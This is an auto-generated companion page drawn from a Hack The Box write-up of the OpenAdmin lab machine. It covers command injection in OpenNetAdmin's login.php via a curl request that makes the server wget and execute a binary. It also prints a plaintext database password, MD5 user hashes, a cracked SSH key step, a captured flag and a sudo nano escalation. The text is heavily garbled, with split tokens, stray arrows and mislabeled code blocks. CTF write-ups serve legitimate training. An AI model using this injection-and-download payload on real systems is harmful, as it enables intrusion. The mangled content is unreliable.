# OpenAdmin - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACCF1B82A833E055`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/OpenAdmin/openadmin-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/OpenAdmin/openadmin-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for OpenAdmin - Write-up.

## Concept

Public write-up for OpenAdmin - Write-up.

## Objective

Reproduce the documented solution for OpenAdmin - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- In there are the database credentials.
- So to upload an execute my reverse shell I tried:
- 2020-08-06
- let list open sockets:

## Tools

nmap, ffuf, curl, wget, python, file, john

## Phases

### analysis: In there are the database credentials.

var

**Expected:** $ cat /
...
/www/html/ona/local/config/database_settings.inc.php

(
array
'databases'
=>
(
array
0
=>
(
array
'db_type'
=>
'mysqli'
,
'db_host'
=>
'localhost'
,
'db_login'
=>
'ona_sys'
,
'db_passwd'
=>
'n1nj4W4rri0R!'
,
'db_database'
=>
'ona_default'
,
'db_debug'
=>
,
false
),
),
'description'
=>
'Default data context'
,
'context_color'
=>
'#D3DBFF'
,
),
);

### exploitation: So to upload an execute my reverse shell I tried:

→ , → , → , → ,

**Expected:** --silent -d
curl
"xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;echo
...
\"
BEGIN
\"
;wget http://{target_ip}:443/80.bin; chmod +x 80.bin; ./80.bin ;echo
...
\"
END
\"
&xajaxargs[]=ping" "http://{target_ip}/ona/login.php"
sed
-n -e
'/BEGIN/,/END/
|
...
p'
tail
-n +2
head
-n -1
|
|

### analysis: 2020-08-06

, → , → , → → , → , → ,

```python
mysql> select * from users;
select * from users;
+----+----------+----------------------------------+-------+---------------------+------------
---------+
```

**Expected:** | sessions
|
| subnet_types
|
| subnets
|
| sys_config
|
| tags
|
| users
|
| vlan_campuses
|
| vlans
|
+------------------------+
40 rows in set (0.00 sec)
...
| id | username | password
| level | ctime
| atime
|
...
+----+----------+----------------------------------+-------+---------------------+------------
---------+
...
| 1 | guest
| 098f6bcd4621d373cade4e832627b4f6 |
0 | 2020-03-13 15:46:03 | 2020-03-13
15:46:03 |
...
| 2 | admin
| 21232f297a57a5a743894a0e4a801fc3 |
0 | 2020-03-13 15:45:04 | 2020-03-13
15:45:04 |
...
+----+----------+----------------------------------+-------+---------------------+------------
---------+
...
2 rows in set (0.00 sec)

### analysis: let list open sockets:

, → , → , → , → , → → ,

**Expected:** tcp LISTEN 0
80
127.0.0.1:3306
0.0.0.0:*
...
tcp LISTEN 0
128
127.0.0.1:52846
0.0.0.0:*
...
tcp LISTEN 0
128
{target_ip}%lo:53
0.0.0.0:*
...
tcp LISTEN 0
128
0.0.0.0:22
0.0.0.0:*
...
tcp LISTEN 14
128
*:80
*:*
...
tcp LISTEN 0
128
[::]:22
[::]:*

### analysis: There is a login page on 127.0.0.1:52846, let’s try to login with the creds we found on the database.

, →

```bash
curl -X POST http://127.0.0.1:52846/index.php --data
'username=admin&password=<REDACTED_SECRET>'
```

### analysis: In

, → → , → ,

**Expected:** index.php
...

### analysis: :

→ ,

**Expected:** $ ssh2john id_rsa
/usr/bin/ssh2john:103: DeprecationWarning: decodestring() is a deprecated alias since Python
3.1, use decodebytes()

### analysis: TL;DR

, →

**Expected:** $ ssh joanna@{target_ip} -i id_rsa
joanna@openadmin:~$ cat user.txt
c9b2cf07d40807e62af62660f0c81b5f
...
$ sudo -l
Matching Defaults entries for joanna on openadmin:
env_reset, mail_badpass,
secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
...
User joanna may run the following commands on openadmin:
(ALL) NOPASSWD: /bin/nano /opt/priv

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/OpenAdmin/openadmin-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/OpenAdmin/openadmin-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
